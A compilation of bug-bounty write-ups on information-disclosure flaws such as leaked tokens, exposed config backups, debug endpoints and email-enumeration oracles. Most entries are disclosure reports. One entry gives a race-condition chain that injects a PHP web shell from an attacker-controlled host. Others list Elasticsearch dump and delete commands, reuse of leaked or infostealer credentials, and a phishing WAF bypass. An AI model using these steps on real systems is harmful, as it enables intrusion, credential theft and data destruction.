# Information Disclosure — Techniques

80 step-by-step write-ups.

## The Password Was in the JSON: A WordPress REST API Access-Control Bug in Secure Custom Fields

**Target:** Secure Custom Fields (SCF) WordPress plugin 6.9.6

**Severity/Bounty:** - (duplicate of earlier report)

1. Read acf_rest_reference_is_exposable() in SCF 6.9.6 and found it only called WP_REST_Posts_Controller::check_read_permission(), which returns true for any published post regardless of post_password.
2. Stood up WordPress 7.1.3 with SCF 6.9.6 on PHP 8.2 and created a published password-protected post (ID 11) plus a public post with no password (ID 12).
3. Created a field group with a Post Object field set to Return format "Post Object", location Post Type = Post, and "Show in REST API" enabled, then pointed post 12 at post 11.
4. Sent an unauthenticated GET /wp-json/wp/v2/posts?search=SCF%20public%20source - the _source.formatted_value contained post_password and post_content of the protected post.
5. Sent GET /wp-json/wp/v2/posts/12?acf_format=standard and got the same full WP_Post object under the field.
6. Sent the control request GET /wp-json/wp/v2/posts/11, which returned content.rendered empty with protected:true and no post_password field, isolating the bug to SCF's formatter.
7. Reported upstream; it was closed as a duplicate and fixed in SCF 6.9.7 by adding a post_password_required() check to the shared acf_rest_reference_is_exposable() helper.

Root cause: the plugin's permission check covered post-level readability but not the content-level password boundary, then serialized the raw WP_Post object including post_password into REST responses.

> Source: https://medium.com/@Burrit00/the-password-was-in-the-json-a-wordpress-rest-api-access-control-bug-in-secure-custom-fields-5c12952970d2

---

## How a Single Leaked Client Secret Exposed a Private GitHub Repo

**Target:** Unnamed SaaS company (redacted as graph.example.com), authorized assessment

**Severity/Bounty:** Critical (as stated)

1. Pulled the target's public frontend JavaScript bundle and found an OAuth App client_secret shipped in plaintext.
2. Requested GET https://graph.example.com/oauth/access_token?client_id=REDACTED&client_secret=REDACTED&grant_type=client_credentials, receiving a valid bearer app access_token.
3. Queried the provider's Graph API subscriptions endpoint with that app token, which returned the app's webhook subscriptions including internal callback URLs.
4. Sent a plain GET to each leaked webhook URL; one responded with HTTP 500 and a full Laravel framework debug page (debug: true, env: production) exposing paths, framework versions and a git commit hash.
5. Read the JSON report embedded in the debug page, which contained the deployed app's git remote URL with an admin-scoped GitHub Personal Access Token baked into it.
6. Validated the PAT using metadata-only GitHub API calls (no source read or write) to confirm admin access to the private repository, then disclosed; the org revoked the token and rotated secrets.
Root cause: Server-only OAuth app secret hardcoded in a public JS bundle, Laravel debug mode left enabled in production, and a GitHub PAT embedded in the git remote URL, chaining into private repo admin access.

> Source: https://s5treak.medium.com/how-a-single-leaked-client-secret-exposed-a-private-github-repo-11e755be2d07

---

## How I Found My First Bug: Information Disclosure via Exposed Directory Listing

**Target:** bug bounty program subdomain (unnamed), January 2025

**Severity/Bounty:** closed as duplicate

1. Subdomain enumeration surfaced a subdomain that appeared dead, returning "Page not found" when browsed directly.
2. Ran directory fuzzing against it instead of dropping it: `ffuf -u https://sub.domain.com/FUZZ -w wordlist.txt -mc 200`.
3. One path returned 200 and exposed a hidden `static` directory: `https://sub.domain.com/static/`.
4. Navigating there returned an open directory index ("Index of /static") instead of a 403, listing the full file tree.
5. Pulled the exposed config assets from the index: `idpselect.js`, `idpselect_config.js`, and internal paths such as `/admin/js/jquery.min.js`.
6. Noted `.svn/` directories present on the production server (403 on some paths), indicating version-control artifacts.
7. Submitted the finding; the program closed it as a duplicate, and a later recheck showed `.svn/` and internal test paths had been removed.
Root cause: Directory listing left enabled on a production `/static/` path, exposing config JavaScript and .svn artifacts.

> Source: https://medium.com/@atitofffff/how-i-found-my-first-bug-information-disclosure-via-exposed-directory-listing-5589bc190c5c

---

## The Debugging File Nobody Removed Before Shipping: Secrets Exposed Through a Public Source Map

**Target:** Glasswing Analytics (business-intelligence dashboard platform)

1. Requested the deployed bundle's map file directly: GET /static/js/main.a8f3e9.js.map, which returned several MB of source-map JSON.
2. Fed the source map into a source-map-aware reconstruction tool to recover the original readable frontend source (file names, functions, inline comments).
3. Grepped the reconstructed source for API-key/credential string literals and third-party SDK initializations, finding a hardcoded key for a third-party analytics/error-monitoring service in a staging-flavored config file.
4. Validated the key with a read-only call: GET https://api.monitoring-service.com/v1/projects with header Authorization: Bearer <recovered-key>.
5. Confirmed the response listed Glasswing's monitoring projects, including internal staging/pre-production environment names not publicly documented, proving account-level read access.
6. Noted internal admin API endpoint paths present in the reconstructed source but absent from observed traffic; did not probe them, flagged as secondary observation.
7. Reported and limited testing to the single read-only key-validation call; vendor removed source maps from production and rotated the key within a week.
Root cause: Production build deploys .map files alongside the minified bundle without access restriction, exposing reconstructable source that hardcodes an overprivileged third-party monitoring API key.

> Source: https://medium.com/@t4nv1/the-debugging-file-nobody-removed-before-shipping-secrets-exposed-through-a-public-source-map-420ce5afddcc

---

## Unauthenticated Spring Boot Actuator: Credential-Shaped Secrets Leaking from /actuator/env and /actuator/loggers

**Target:** Unnamed financial company's factoring backend (factoring-**.**.ru), Standoff365 report #37252

**Severity/Bounty:** High (self-rated, CWE-200), closed as duplicate of #37053

1. Requested https://factoring-**.**.ru/actuator/loggers with no credentials and got 200 OK.
2. Found two logger entries whose configuredLevel held non-log-level values: com.**.factoring.integration.s3 = "AKIA****************" and com.**.factoring.signing.hmac = "4414********************".
3. Requested /actuator/env unauthenticated; the same two values appeared in clear text under **.integration.s3.access-key and **.integration.signing.hmac-secret, while encryption.aes-key, jwt.signing-key, keycloak.client-secret and spring.datasource.password were masked as ******.
4. Requested /actuator/configprops: a differently named S3 credential there was correctly masked, confirming a targeted sanitizer override rather than a disabled control.
5. Requested /actuator/heapdump and got 404, showing the Actuator surface was only selectively exposed.
6. Harvested further detail from env: the production Kubernetes secret name, an internal service hostname, and an admin key-rotation path (returned 401 with a Bearer challenge; not probed further).
Root cause: Spring Boot Actuator management endpoints were exposed without authentication, and two credential-like properties were allow-listed past the value sanitizer.

> Source: https://medium.com/@abdoalkaser53/unauthenticated-spring-boot-actuator-credential-shaped-secrets-leaking-from-actuator-env-and-4f9649a41656

---

## I Didn’t Even Open Burp Suite — One URL Change Exposed Hidden WordPress Content

**Target:** WordPress target (anonymized)

**Severity/Bounty:** High (Duplicate)

1. Identified a WordPress endpoint exposing a print feature formatted as /archives/[POST_ID]/?print=pdf.
2. Modified the query parameter directly in the browser to ?print=print-custom&post_status=private&posts_per_page=10, which retrieved private posts without authentication.
3. Changed post_status to draft and pending-review, successfully retrieving unpublished drafts and review queues without authentication.
Root cause: The custom print handler parsed REQUEST_URI, removed only the print parameter, and blindly passed the remaining untrusted query parameters directly into query_posts() without verifying authentication or authorization for restricted post statuses.

> Source: https://bugbountywizard.app/i-didnt-even-open-burp-suite-one-url-change-exposed-hidden-wordpress-content-04c2a56125d2

---

## Information Disclosure via Exposed Swagger Config

**Target:** Undisclosed Stage Ops Platform (public.stage.ops.example.me)

**Severity/Bounty:** Bounty awarded

1. Discovered the subdomain https://public.stage.ops.example.me/ and fuzzed for hidden API documentation paths using ffuf.
2. Found the Swagger configuration endpoint /api/v3/api-docs/swagger-config, which initially returned HTTP 418 I'm a teapot.
3. Bypassed host routing restrictions by modifying the Host request header, gaining access to /api/v3/api-docs/Internal%20APIs.
4. Retrieved the full 877 KB unauthenticated OpenAPI specification revealing 756 internal endpoints, admin SSO authentication flows, internal MongoDB connectors, and staging dataset references.
Root cause: Internal Swagger/OpenAPI documentation endpoints were bound to public interfaces with missing authentication and incomplete Host header filtering.

> Source: https://medium.com/@v01d19/information-disclosure-via-exposed-swagger-config-dafee40ab215

---

## How I Found Account Enumeration Hiding Across Two Endpoints

**Target:** Undisclosed social/creator platform (responsible disclosure, pending triage as of May 31, 2026)

**Severity/Bounty:** Medium (both findings)

Finding 1 — Email Change Feature (authenticated):
1. Log in and navigate to Account Settings → Email.
2. Intercept the email-change request in Burp Suite — send to Repeater.
3. Replace the new email value with any email to check — send request.
4. Response reveals: EMAIL_ALREADY_REGISTERED (account exists) or code:"OK" (no account) — precise oracle for any email.

Finding 2 — Forgot Password (unauthenticated):
1. Submit any email on the /ForgotPassword page — no account required.
2. Observe response: code:"OK" (email is registered) or USER_NOT_FOUND (email not registered).
3. Any unauthenticated user can enumerate all registered email addresses.

Root cause: Both endpoints returned distinct, machine-readable response codes (EMAIL_ALREADY_REGISTERED vs OK, USER_NOT_FOUND vs OK) that precisely disclosed whether an email was registered, rather than a generic uniform response for both cases.

> Source: https://medium.com/@Rahul.Masal/how-i-found-account-enumeration-hiding-across-two-endpoints-c12013a78cb6

---

## Unauthenticated Email Injection — Turning a Transactional Email Endpoint into a Phishing Delivery System

**Target:** REI (rei.com — real bug bounty finding)

1. Identify POST /used/emails/v1/confirmation — a trade-in confirmation email endpoint.
2. Strip all authentication from the request (no cookies, no auth header) — server responds: HTTP 202 Accepted, email queued.
3. The request body accepts: memberEmail (attacker-controlled recipient), memberName, orderId, items (URL in item content).
4. Inject a malicious URL in the items field — server sends an email from REI's legitimate domain containing attacker-controlled content and a clickable external link.
5. Bypass WAF URL filtering: test URL encoding and parser inconsistencies to deliver the malicious URL through any content filter.
Root cause: Transactional email endpoint accepted unauthenticated requests; recipient address and content came directly from client-supplied parameters; no authentication, no CSRF protection, no recipient ownership verification; org's legitimate sending infrastructure used to deliver attacker-controlled phishing content.

> Source: https://medium.com/@redhunter01/unauthenticated-email-injection-turning-a-transactional-email-endpoint-into-a-phishing-delivery-cefcfe7e39ab

---

## Race condition to RCE

**Target:** N/A (reference: HACKTRICKS)

The hxp 36C3 CTF `includer` challenge demonstrated the complete chain.

1. Start request **A** with `file=compress.zlib://http://attacker/...`.
2. Reply with valid HTTP headers, advertise a body longer than the harmless prefix, send only benign raw bytes, and keep the socket open. PHP creates and progressively fills its seekable temporary backing file.
3. Disclose the temporary directory and exact `php...` filename while request A is blocked. In the original challenge, a long attacker-controlled response field also filled PHP's output buffer so the random directory was returned before the request completed.
4. Start request **B** using the literal temporary pathname. Its `file_get_contents()` validation sees only the harmless prefix.
5. Immediately append raw `<?php ... ?>` bytes through request A's still-open upstream socket.
6. Win the race so request B executes the changed file in its subsequent `include_once()`.

A minimal attacker-controlled HTTP endpoint behaves like this:

```python
conn.sendall(b"HTTP/1.1 200 OK\r\n"
             b"Content-Length: 100000\r\n"
             b"Connection: close\r\n\r\nSAFE\n")
# Leak the php... path and start the local check/include request here.
wait_for_check_request()
conn.sendall(b'<?php system($_GET["cmd"]); ?>')
```

The large declared `Content-Length` is a synchronization primitive: it prevents PHP from observing end-of-body after the safe prefix. Do not close the connection until the payload has been copied and the competing local include has run.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Exposed WordPress debug.log Revealing Paths, DB Users and API Keys ($150, CWE-215)

**Target:** WordPress site (redacted)

**Severity/Bounty:** $150

1. On a WordPress site, request /wp-content/debug.log.
2. The file is served as plain text, exposing PHP notices with absolute paths, a DB connection error with the username, and a plugin config line naming an API key.
3. Use the leaked paths, usernames and keys to target vulnerable plugins and support brute-force or further access.
Root cause: WP_DEBUG_LOG was enabled in production and the debug.log file was left in a web-accessible directory.

> Source: https://medium.com/@rupaitanudas/how-i-discovered-my-first-bug-worth-150-for-information-exposure-through-debug-logs-cwe-215-6a66dd10b21b

---

## GitHub PAT Hardcoded in an Electron App .env Grants Repository Access

**Target:** Electron desktop app (.asar bundle)

1. Obtain the Electron desktop app and unpack its ASAR archive: `npx asar extract path/to/app.asar extracted/`.
2. Search the extracted tree for configuration and secret files: `.env`, `config.json`, `*.js`, `*.json`.
3. Read the `GH_TOKEN` variable found in the shipped `.env` — it held a GitHub Personal Access Token.
4. Validate the token against the GitHub API: `curl -H "Authorization: token <GH_TOKEN>" https://api.github.com/user` and enumerate its scopes/repositories.
5. With repo scope, read the company's private repositories (source, CI/CD configs, secrets) — the report's impact was source-code and supply-chain exposure.
Root cause: A build-time `.env` containing a live GitHub PAT was bundled into the shipped Electron ASAR archive, so unpacking the desktop client yields repository credentials.

> Source: https://medium.com/@loaymorad11/get-easy-50-000-bugbounty-hunting-from-hackerone-program-e5a119d2af0c

---

## App_ID / App_Key Hardcoded in Client-Side JavaScript Grants API Access ($150)

**Target:** unnamed program

**Severity/Bounty:** $150

1. Collect the target's JavaScript bundles (page source, Burp history, source maps).
2. Grep the bundles for credential keywords: `app_id`, `app_key`, `secret`, `apiKey`, `token`.
3. Extract the App_ID/App_Key pair and identify the API host that consumes it.
4. Call that API with the extracted credentials to prove authorised access to the service's data/functions.
Root cause: A third-party API's App_ID/App_Key pair was embedded in client-side JavaScript, exposing long-lived credentials to anyone who reads the bundle.

> Source: https://medium.com/@dhananjay_00/how-i-discovered-sensitive-app-id-and-app-key-disclosure-in-a-javascript-file-and-earned-150-ad3fb7f942bc

---

## Infostealer Logs Yield Corporate ServiceNow Credentials and Employee PII

**Target:** microsoft.service-now.com

1. Query an infostealer-log search engine (WhiteIntel) for the corporate domain (`*.microsoft.com`).
2. Filter for corporate IT instances rather than consumer accounts; identify `microsoft.service-now.com`.
3. Retrieve the leaked employee credentials for that instance from the stealer logs.
4. Open the ServiceNow login (`/login.do`) — SSO was not enforced — and authenticate with the leaked password.
5. Access tickets, HR documents and PII, then report the exposure.
Root cause: Corporate ServiceNow accepted local username/password logins for accounts whose credentials had been harvested by infostealer malware, and no MFA/SSO enforcement blocked their reuse.

> Source: https://medium.com/@moblig/how-i-accessed-microsofts-servicenow-exposing-all-microsoft-employee-emails-chat-support-5f8d535eb63b

---

## Exposed wp-config.php Backup Leaks Database Credentials on a .gov Site

**Target:** .gov WordPress subdomain

1. Enumerate subdomains with subfinder.
2. Content-discover common backup/config filenames on each host: `wp-config.php.bak`, `wp-config.php~`, `.swp`, `.old`, `.txt`.
3. Retrieve the backup (`wget`) and read `DB_NAME` / `DB_USER` / `DB_PASSWORD` plus authentication keys and salts.
4. Note the adjacent exposure: `xmlrpc.php` enabled and usernames enumerable with WPScan.
5. Report — the database was not externally reachable, but the credentials give internal attackers full DB access.
Root cause: A WordPress configuration backup containing live database credentials and salts was left in the webroot and served as a static file.

> Source: https://medium.com/@jenroots/how-i-found-exposed-db-creds-on-gov-site-24588d9eb9c8

---

## Source Code Disclosure on IBM Subdomains Leaks User PII and Internal Scripts

**Target:** IBM subdomains (unnamed)

1. Browse candidate subdomains that render blank pages.
2. View source / open devtools — the HTML still contains embedded scripts, internal paths and personal information about a user.
3. Follow the disclosed script and path references to further internal content.
4. Report the information disclosure.
Root cause: Pages returned HTML that still embedded source scripts and personal data even though the rendered page was blank, exposing internal implementation details and PII.

> Source: https://medium.com/@anonymousshetty2003/information-disclosure-in-top-500-company-through-source-code-fe91a7806acc

---

## Hashed Passwords and Sensitive Data Exposed on a Dutch Government Website

**Target:** Dutch government website

1. During routine analysis, locate the page/endpoint that returns the data.
2. Inspect the response: it contains password hashes and other sensitive fields.
3. Assess the hash algorithm and crackability, and the sensitivity of the exposed records.
4. Report through the site's disclosure program.
Root cause: A page/endpoint served password hashes and other sensitive records to any visitor, with no access control on the data source.

> Source: https://medium.com/@anonymousshetty2003/uncovering-vulnerabilities-my-discovery-of-hashed-passwords-on-a-dutch-government-website-f30969e6ebbc

---

## Zendesk Placeholder Injection Exfiltrates User Data Through Support Tickets

**Target:** Zendesk helpdesk (via a bug bounty program)

1. In a Zendesk-backed support portal, create a ticket and add the victim as CC.
2. In the ticket body/fields, inject placeholder templates: `{{ticket.ccs[0].name}}`, `{{ticket.ccs[0].phone}}`, `{{ticket.ccs[0].custom_fields}}`, `{{ticket.ccs[0].notes}}`.
3. Submit the ticket — Zendesk renders the placeholders when the ticket is created.
4. Read the rendered ticket to obtain the victim's name, phone, custom fields and notes.
5. Repeat with other placeholder paths to walk the CC list and profile data.
Root cause: Zendesk's placeholder/template engine rendered attacker-supplied `{{...}}` placeholders in support tickets, letting the attacker pull other users' profile fields into a ticket they could read.

> Source: https://rikeshbaniya.medium.com/tale-of-zendesk-0-day-and-a-potential-25k-bounty-61bcf9c5dc06

---

## Forgot-Password Username Lookup Leaks Every User's Email Address

**Target:** private HackerOne program (cloud storage service)

1. Open the forgot-password form, which accepts "email or username".
2. Submit a username and watch the response in Burp — the linked email address is reflected back.
3. Try arbitrary usernames; each returns the corresponding account email.
4. Enumerate usernames to build a username→email mapping for phishing or credential attacks.
Root cause: The forgot-password handler looked up the account by username and echoed the linked email address in the response, letting anyone map usernames to emails.

> Source: https://medium.com/@banertheinrich/easy-logic-bug-that-leaks-the-email-for-every-user-ef2d9d0cf088

---

## Unauthenticated Investment-Summary Endpoint Leaks Customer PII by Name

**Target:** financial/investment platform (invest.example.com)

1. Dork the target: `site:invest.example.com inurl:GetInvSummary`.
2. Replace the name parameter with any individual's name — the endpoint returns their investment summary.
3. Repeat in an incognito window to confirm no login is required.
4. Harvest names, mobile numbers, folio numbers, addresses and investment summaries.
5. Report the unauthenticated data leak.
Root cause: The GetInvSummary endpoint returned customer investment data for any name without authentication or authorization, exposing PII to unauthenticated visitors.

> Source: https://infosecwriteups.com/exposing-a-data-leak-vulnerability-my-journey-to-discovery-d7222b48d81c

---

## Public Apache JK Status Manager Exposes Load-Balancer Configuration

**Target:** NSE India (www.[redacted].com/status)

1. Google-dork for exposed administration pages on the target.
2. Open the JK Status Manager URL (e.g. `https://www.[redacted].com/status`).
3. Read the exposed workers, load-balancer configuration and server status details.
4. Use the internal hostnames/ports for further targeting.
5. Report the security misconfiguration and information leakage.
Root cause: The Apache JK Status Manager interface was publicly reachable without authentication, exposing load-balancer worker configuration and internal server details.

> Source: https://medium.com/@jagdishdammala/discovering-my-first-vulnerability-in-a-few-minutes-6bbc9419cbfc

---

## Exposed .htaccess and web.config Files via Directory Brute Force

**Target:** private program (target.com)

1. Run `dirsearch -u https://target.com -i 200,300-399,401,403,500 -r`.
2. Note 200 responses for `.htaccess` and `web.config`.
3. Fetch both in a browser/curl to confirm they are served as static files.
4. Read rewrite rules, auth configuration and any embedded credentials/paths.
5. Report as sensitive file exposure.
Root cause: Server configuration files (.htaccess, web.config) were left in the webroot and served as static content, disclosing rewrite/auth rules and internal paths.

> Source: https://medium.com/@josuofficial327/my-first-bounty-fdddb7ef5611

---

## Moodle config.php.save Backup Exposes Database Credentials

**Target:** private program (Moodle site)

1. Run `dirsearch -u https://example.com/ -t 150 -x 403,404,500,429 -i 200,301,302 --random-agent`.
2. Among the 200s, find `config.php.save`.
3. Open it: it contains the DB username (`dbuser`), password (`dbpass`) and other critical settings.
4. Use the credentials against the database (if reachable) or for lateral movement.
5. Report the backup-file exposure.
Root cause: An editor backup of Moodle's config.php was left in the webroot and served as a static file, exposing live database credentials.

> Source: https://medium.com/@mrcix/sensitive-data-exposure-in-a-moodle-config-file-648ca3d54676

---

## AEM Endpoints and Hardcoded Credentials Expose an Entire IT Infrastructure

**Target:** sub.domain.com (AEM CMS, Java)

1. Fingerprint the target as Adobe Experience Manager (AEM) running on Java.
2. Fuzz with an AEM/JSP wordlist: `/crx/packmgr/index.jsp`, `/etc.feed.xml`, `/crx/bin.ext.json`, `/crx/.ext.infinity.json`.
3. Open `/etc/feed.xml` (and related `/etc/` paths) — they leak configuration and package data.
4. Extract hardcoded credentials from the exposed config/scripts.
5. Reuse the credentials against the organisation's IT infrastructure and cloud services to complete the compromise.
Root cause: Exposed AEM management/config endpoints returned internal configuration containing hardcoded credentials, which were reused to access the organisation's IT infrastructure and cloud services.

> Source: https://medium.com/@0xbedo/how-i-hacked-an-entire-companys-it-infrastructure-by-uncovering-a-critical-bug-through-effective-8322d4d763a8

---

## EXIF Metadata Left Intact on Images Uploaded to a NASA WordPress Site

**Target:** NASA subdomain (WordPress)

1. Recon the in-scope NASA hosts (subdomain enum, directory brute force, port scan) and shortlist content-management surfaces.
2. Find an image-upload feature backed by WordPress and collect the publicly served image URLs.
3. Download an uploaded image and inspect its metadata with `exiftool` — the EXIF block is fully intact.
4. Read the leak: creation date/time, GPS coordinates and city, author name and telephone number, document ID, camera and software.
5. Report the metadata-not-stripped issue (accepted, downgraded to P5/informational).
Root cause: The upload pipeline stored and served user images without stripping EXIF metadata, exposing GPS coordinates, author name/phone and document identifiers to anyone who downloaded the file.

> Source: https://rootxabit.medium.com/how-i-found-a-bug-in-nasa-f76800eaf3b9

---

## GitHub Repository Leak Exposes Transaction Data, Access Keys and Card Data ($650)

**Target:** large e-commerce platform

**Severity/Bounty:** $650

1. Run recon on the target's organisation: enumerate subdomains, then look for the company's public/forgotten GitHub repositories and org members.
2. Search the org's repos and commit history for credentials and data dumps (keys, `.env`, SQL dumps, CSVs).
3. One repository contains sensitive customer transaction data, exposed access keys and credit-card-related information.
4. Validate the access keys against the related service to confirm they are live (read-only check).
5. Report the leak with repo paths, commit hashes and the confirmed live key.
Root cause: A forgotten public GitHub repository belonging to the organisation contained customer transaction data and live access keys, exposing both PII and cloud credentials.

> Source: https://myselfakash20.medium.com/how-i-earned-650-using-just-recon-a-bug-hunters-success-story-4d78788e46a5

---

## WordPress Backup File in the Webroot Leaks Database Credentials

**Target:** UK educational website (WordPress)

1. Fingerprint the site with Wappalyzer — WordPress.
2. Skip straight to content discovery: `gobuster dir -u https://target -w wordlist -x zip,tar,gz,sql,bak,txt`.
3. Find a downloadable WordPress backup (site archive / `wp-config` backup) in the webroot.
4. Extract it and read `wp-config.php` — the SQL host, database name, user and password are in plaintext.
5. Report the exposed backup and the credential disclosure (test DB access only if in scope).
Root cause: A full WordPress backup archive was left in the webroot and downloadable, exposing wp-config.php with the live database credentials.

> Source: https://medium.com/@shaikhminhaz1975/how-i-hacked-a-website-while-dancing-22c3e1cd3431

---

## Web-Archive Archaeology Plus a %40 Search Filter Finds a Bank's Sensitive Data

**Target:** Barclays (web archive snapshots)

1. Standard recon (subdomains, dorks, Shodan, Censys) yields nothing — switch to the Web Archive.
2. Pull historical URLs: `https://web.archive.org/cdx/search/cdx?url=*.target.com&output=text&fl=original&collapse=urlkey`.
3. Shortlist old endpoints and forgotten subdomains that no longer appear on the live site.
4. On one archived search/find feature, use `%40` (URL-encoded `@`) as the query — it filters results down to records containing email addresses.
5. The response discloses emails plus CSRF tokens, UUIDs, password hashes and password-reset endpoints.
6. Report the sensitive information disclosure on the still-live endpoint.
Root cause: A forgotten search endpoint still exposed on the live estate returned full records (emails, CSRF tokens, UUIDs, password hashes, reset links) when queried with a `%40` filter, and the endpoint was only discoverable through archived snapshots.

> Source: https://cybersecuritywriteups.com/unveiling-a-critical-bug-in-one-of-the-worlds-largest-banks-my-barclays-story-34a9fb5f5140

---

## Scheduled-Runs API Discloses Every User's Email and Lets You Invite Users Without Knowing Their Address

**Target:** automation platform (domain.com)

1. Open `/scheduled_runs` and capture the API request that lists run participants.
2. The response includes `email`, `full name` and `username` for users and admins — PII disclosure.
3. Note the invite function normally requires the invitee's email address.
4. Use the user identifiers from the listing to invite any user/admin to your run without knowing their email.
5. Report both the PII disclosure and the invitation bypass.
Root cause: The scheduled-runs endpoints returned full user objects (email, name, username) to any authenticated user and accepted user identifiers for invitations, removing the need to know the invitee's email.

> Source: https://medium.com/@a7madhacck/how-i-abled-to-get-users-admins-pii-disclosure-6c02fef82c11

---

## Google Dork Finds Exposed Government Log Files with Internal IPs and Traffic Data

**Target:** Brazilian Government web server

1. Dork the target for non-obvious hosts: `site:target.com -www -shop -documentation`.
2. Add a keyword to the same dork: `site:target.com -www -shop -documentation "logs"`.
3. One result points at `https://target.com/logs/?goc_wbp=...` — an open log directory.
4. Open it: daily traffic summaries, internal IP addresses and other server details are exposed.
5. Report the directory listing / sensitive log exposure.
Root cause: An application log directory was publicly browsable and unauthenticated, exposing internal IPs, traffic summaries and server details.

> Source: https://medium.com/@josuofficial327/how-to-find-sensitive-log-files-easily-1dd14bb5f221

---

## Exposed Backstage Host Discloses an Okta Token — 10K+ Employee PII and Account Control

**Target:** HackerOne program (example.com)

1. Use Shodan to size the target's estate; note an unusual host belonging to the org.
2. Verify ownership by matching a GitHub username on the host to a LinkedIn profile of an engineer at the company.
3. Browse the host with guest access — `/create` lets you deploy Node.js Lambda functions via GitHub Actions.
4. Open `/dev/config` — the SSO provider configuration is exposed, including a live Okta access token.
5. Use the token against `https://example.oktapreview.com/api/v1/users?limit=25`: read 10K+ employee PII (names, emails, API tokens), deactivate/reactivate or delete users, and add security devices.
Root cause: A development Backstage instance was reachable without authentication and served its `/dev/config` page containing a live Okta API token, granting full user-administration access to the identity provider.

> Source: https://whoisshuvam.medium.com/the-art-of-pwning-okta-for-profit-and-fun-075dedbc4715

---

## Truncated Path on an Orders API Returns Full Customer PII

**Target:** transportation.target.com (order platform)

1. Create a transportation order and note the page calls `GET /v2/orders/<orderId>/offers`.
2. Change the order id — you get 403.
3. Instead truncate the path: request `GET /v2/orders/<orderId>` — it returns the order details (name, address, phone, etc.).
4. Enumerate order ids (sequential) to pull other customers' orders.
5. Report the authorization flaw exposed by the shorter route.
Root cause: Authorization was enforced on the `/offers` sub-resource but not on the parent `/v2/orders/{id}` route, so truncating the path returned any order's PII.

> Source: https://medium.com/@CANITEY/code-flaws-and-consequences-the-bug-that-exposed-pii-3de5251e1484

---

## Downloadable PHP source archive exposed LDAP, SMPP and database credentials

**Target:** Redacted web application

**Severity/Bounty:** Not stated

1. Find a publicly reachable path serving a source archive: `https://target/phpfiles` returns `phpfiles.xz`.
2. Download and extract it: `tar -xvf phpfiles.xz`.
3. Read the PHP sources for hardcoded secrets: LDAP bind credentials, internal IP addresses, SMPP (SMS gateway) credentials and DB connection strings.
4. Reuse the credentials against the exposed services and internal hosts to move from source disclosure to network access.
Root cause: A developer source/backup archive was left inside the web root with no authentication.

> Source: https://medium.com/@bevennyamande/exposure-of-internal-php-source-code-leading-to-credential-sensitive-data-leakage-209383740e1e

---

## Duplicator installer left behind exposed the full WordPress database backup

**Target:** WordPress site (via Duplicator plugin)

**Severity/Bounty:** Not stated (critical)

1. Enumerate the site's directories; find a leftover Duplicator installer directory (`dup-installer/`).
2. Read the installer log - it leaks the database name and paths, which is already information disclosure.
3. Request `dup-installer/database.sql` directly; the full DB backup downloads.
4. Extract all users, password hashes, emails and any other data from the SQL dump.
Root cause: The Duplicator plugin's installer directory and database backup were left in the web root after migration, with no authentication or cleanup.

> Source: https://mr23r0.medium.com/the-database-handover-a-dumb-mistake-critical-bug-f73c99e72e40

---

## Deleted chat attachments stay downloadable after the message is deleted

**Target:** Private HackerOne program (chat system)

**Severity/Bounty:** Not stated (privacy violation)

1. Map the chat system: file uploads plus BOLA probes on messageid, chatid and groupid.
2. Send a message with a file attachment and note the direct attachment URL.
3. Open the attachment in a new tab and copy the storage URL.
4. Delete the message and its attachment from the UI.
5. Request the stored URL again - the file still downloads, so deleted personal data remains accessible.
Root cause: Deletion removes the message record but not the stored attachment object, leaving a known URL serving personal data that the user asked to delete.

> Source: https://rashahacks.medium.com/privacy-violation-in-chat-system-report-writeup-980b39748530

---

## Insurance quote leaks engine and chassis numbers from just a registration plate ($3,000)

**Target:** Insurance web application (India)

**Severity/Bounty:** $3,000

1. Open the bike-insurance renewal flow and enter a registration number.
2. The vehicle-confirmation step returns the engine number and chassis number for that plate.
3. Enter a neighbour's registration number - their engine and chassis numbers are disclosed.
4. Those identifiers are used to create RC records, so the leak enables vehicle identity theft.
Root cause: The vehicle lookup returns full registration data (engine/chassis numbers) to any anonymous user who knows the plate number, with no ownership check.

> Source: https://medium.com/@solocoderider/how-i-got-a-3000-bounty-in-5-min-2e19da81db46

---

## Open Elasticsearch instance: dump, write and delete data

**Target:** Internet-exposed Elasticsearch (:9200)

**Severity/Bounty:** Not stated

1. Probe `http://host:9200/` - the cluster banner and index list answer without authentication.
2. Dump everything: `curl 'http://host:9200/_search?pretty=true&size=1000'` (and per-index `/<index>/_search`).
3. Write data: `curl -X PUT 'http://host:9200/<index>/_doc/1' -H 'Content-Type: application/json' -d '{"a":"b"}'`.
4. Delete or overwrite indices (`DELETE /<index>`) to demonstrate integrity impact.
5. Report the exposure with the data volume and any PII found.
Root cause: Elasticsearch is reachable from the internet with no authentication or network restriction, so the REST API grants full read/write/delete on every index.

> Source: https://systemweakness.com/exploiting-elastic-search-instances-ae6aa9c501e

---

## Reverse-IP lookup found a backup ZIP with database credentials on a shared server

**Target:** Donation website (private program, redacted.com)

**Severity/Bounty:** Not stated (paid)

1. No bug on the main site, so pivot: reverse-IP the server with hackertarget's Reverse IP to find other sites hosted on it.
2. Pick a co-hosted site and directory-browse it - a full `redacted.com.zip` backup is sitting in the web root.
3. Download the archive and read the config for the database login.
4. Log into the database through Adminer (also exposed) and confirm access to the production data.
Root cause: A backup archive and an Adminer instance were left on a shared host with no authentication, and the backup contained live database credentials.

> Source: https://medium.com/@b0x_in/developer-and-negligence-882f90ff3814

---

## Stormshield SNS failover auth leaks the password in a GET query string

**Target:** Stormshield Network Security (SNS) 4.3.7

**Severity/Bounty:** Not stated (vendor: minor, won't fix)

1. On the SNS login page with SSO modules configured, watch the authentication requests: method 1 (LDAP) is a POST.
2. When method 1 fails (typo in the password, or timeout), the appliance falls back to method 2 and - because it cannot chain POSTs - re-sends the credentials as a GET.
3. The GET carries username and password in cleartext in the query string.
4. That URL is stored in the user's browser history, and in any TLS-intercepting SIEM/EDR/proxy log.
5. Report it as credential disclosure via URL; Stormshield classified it as a minor inconvenience.
Root cause: The authentication failover path converts the credential submission from POST to GET, putting the password into the URL where it is retained by browser history and any logging middlebox.

> Source: https://medium.com/@mehdi.alouache/stormshield-sns-cleartext-password-leak-b436ef312fe9

---

## TYPO3 directory listing exposed SQL dumps with static data (HackerOne #4)

**Target:** Private program (TYPO3 site, redacted)

**Severity/Bounty:** Not stated

1. Enumerate subdomains with subfinder + httpx, then walk the main site manually (robots.txt disallowed paths first) and fingerprint the stack with Wappalyzer - it is TYPO3.
2. Run dirsearch against the host; it flags `https://www.target.com/typo3conf/ext/`, which has directory listing enabled.
3. Browse the listing manually - every extension directory is exposed, including `ext/static_info_tables`.
